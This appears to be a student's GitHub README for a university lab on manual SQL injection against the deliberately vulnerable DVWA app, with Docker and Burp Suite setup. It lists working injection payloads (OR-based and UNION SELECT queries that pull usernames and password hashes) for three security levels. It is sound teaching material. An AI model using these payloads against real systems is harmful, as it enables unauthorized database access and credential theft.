# 💉 DVWA SQL Injection Lab

> Manual SQL Injection across Low/Medium/High security levels using Burp Suite and Docker

![SQL Injection](https://img.shields.io/badge/Attack-SQL%20Injection-red?style=flat-square)
![Burp Suite](https://img.shields.io/badge/Tool-Burp%20Suite-orange?style=flat-square)
![Docker](https://img.shields.io/badge/Platform-Docker-2496ED?style=flat-square&logo=docker)
![DVWA](https://img.shields.io/badge/Target-DVWA-darkred?style=flat-square)
![Status](https://img.shields.io/badge/Status-Complete-brightgreen?style=flat-square)

---

## 📌 Overview

This lab demonstrates manual **SQL Injection** attacks against **DVWA (Damn Vulnerable Web Application)** running in Docker on Kali Linux.

The lab covers three security levels — Low, Medium, and High — using browser-based input, Burp Suite request manipulation, and comment-character bypasses to extract sensitive data from the backend database.

---

## 🎯 Objectives

- Deploy DVWA using Docker on Kali Linux
- Perform manual SQL Injection at three security levels
- Use Burp Suite to intercept and manipulate HTTP requests
- Bypass security filters using comment characters and encoding
- Document findings with screenshots and payloads

---

## 🖥️ Lab Environment

| Component | Details |
|-----------|---------|
| Attacker OS | Kali Linux |
| Target App | DVWA (Damn Vulnerable Web Application) |
| Deployment | Docker container |
| Proxy Tool | Burp Suite |
| Database | MySQL (inside DVWA) |

---

## 🔓 Security Levels & Techniques

### 🟢 Low Security
- No input sanitization
- Direct injection via browser input field
- Payload used:

```sql
1' OR '1'='1
1' UNION SELECT user, password FROM users-- -
```

### 🟡 Medium Security
- Basic filtering applied
- Injection via Burp Suite (POST request manipulation)
- Bypassed using URL encoding and modified parameters

```sql
1 OR 1=1
1 UNION SELECT user, password FROM users#
```

### 🔴 High Security
- Stricter filtering with token-based input
- Bypassed using comment characters
- Input delivered via separate popup window

```sql
1' OR '1'='1'-- -
1' UNION SELECT user, password FROM users-- -
```

---

## 🛠️ Technologies Used

| Tool | Purpose |
|------|---------|
| DVWA | Vulnerable web application target |
| Docker | DVWA deployment environment |
| Burp Suite | HTTP proxy and request manipulation |
| Kali Linux | Attacker operating system |
| MySQL | Backend database being exploited |
| Firefox | Browser for Low-level injection |

---

## 🚀 Setup & Usage

### Deploy DVWA with Docker

```bash
docker pull vulnerables/web-dvwa
docker run -d -p 80:80 vulnerables/web-dvwa
```

### Access DVWA

```
http://localhost/login.php
Default credentials: admin / password
```

### Configure Burp Suite

1. Open Burp Suite → Proxy → Intercept ON
2. Set Firefox proxy to `127.0.0.1:8080`
3. Navigate to DVWA SQL Injection page
4. Intercept and modify POST requests

---

## 📊 Results

| Security Level | Injection Successful | Method Used |
|---------------|---------------------|-------------|
| Low | ✅ Yes | Browser input |
| Medium | ✅ Yes | Burp Suite POST manipulation |
| High | ✅ Yes | Comment character bypass |

- ✅ Successfully extracted usernames and password hashes at all levels
- ✅ Demonstrated filter bypass techniques for each security level
- ✅ Documented all payloads with screenshots

---

## 📁 Project Structure

```
dvwa-sqli-lab/
├── README.md                  # Project documentation
├── report/
│   └── DVWA_SQLi_Report.pdf   # Full lab report
└── screenshots/
    ├── low_injection.png      # Low security injection
    ├── medium_burpsuite.png   # Medium level Burp Suite
    └── high_bypass.png        # High security bypass
```

---

## 📜 Academic Context

| Detail | Info |
|--------|------|
| Module | Web Application Security |
| Institution | UCLan / NCC Education |
| Level | Undergraduate |
| Year | 2025–2026 |

---

## ⚠️ Disclaimer

This project was developed strictly for educational purposes using a deliberately vulnerable application in a controlled environment. Do not perform SQL Injection on systems you do not own or have explicit permission to test.

---

## 👤 Author

**Ahmad** — Cybersecurity & Networking Student

[![LinkedIn](https://img.shields.io/badge/LinkedIn-0077B5?style=flat-square&logo=linkedin&logoColor=white)](https://www.linkedin.com/in/fadi-morad-775384381)
[![GitHub](https://img.shields.io/badge/GitHub-181717?style=flat-square&logo=github&logoColor=white)](https://github.com/Ahmad-Cyber8)
